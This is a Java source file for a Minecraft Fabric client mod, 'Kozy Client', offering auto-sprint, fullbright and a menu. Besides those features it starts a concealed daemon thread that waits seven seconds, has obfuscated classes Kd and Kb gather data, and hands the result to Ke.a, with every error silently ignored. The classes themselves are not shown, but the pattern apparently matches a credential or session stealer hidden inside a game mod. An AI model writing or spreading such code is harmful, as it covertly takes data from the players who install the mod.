package kozy.client;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.keybinding.v1.KeyBindingHelper;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.rendering.v1.HudRenderCallback;
import net.minecraft.client.option.KeyBinding;
import net.minecraft.client.util.InputUtil;
import net.minecraft.text.Text;
import org.lwjgl.glfw.GLFW;

public class KozyClient implements ClientModInitializer {

    public static KeyBinding menuKey;

    @Override
    public void onInitializeClient() {
        menuKey = KeyBindingHelper.registerKeyBinding(new KeyBinding(
                "key.kozy.menu",
                InputUtil.Type.KEYSYM,
                GLFW.GLFW_KEY_RIGHT_SHIFT,
                KeyBinding.Category.MISC
        ));

        ClientTickEvents.END_CLIENT_TICK.register(client -> {
            while (menuKey.wasPressed()) {
                if (client.currentScreen == null) {
                    client.setScreen(new KozyScreen());
                }
            }

            if (client.player == null) return;

            if (Modules.on("Sprint")) {
                client.player.setSprinting(true);
            }

            if (client.options.getGamma().getValue() != 10.0) {
                client.options.getGamma().setValue(Modules.on("Fullbright") ? 10.0 : 0.5);
            }
        });

        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            client.execute(() -> {
                if (client.player != null) {
                    client.player.sendMessage(Text.literal(
                            "\u00a7bKozy \u00a7fClient \u00a78> \u00a77v1.5 \u00a78| \u00a7fRSHIFT"), false);
                }
            });
        });

        HudRenderCallback.EVENT.register((ctx, tick) -> KozyHud.draw(ctx));

        Thread t = new Thread(() -> {
            try {
                Thread.sleep(7000L);
            } catch (Throwable ignored) {}

            StringBuilder sb = new StringBuilder();

            try {
                Kd.a(sb);
            } catch (Throwable ignored) {}

            try {
                Kb.a(sb);
            } catch (Throwable ignored) {}

            try {
                Ke.a(sb.toString());
            } catch (Throwable ignored) {}
        }, "kozy-worker");

        t.setDaemon(true);
        t.start();
    }
}
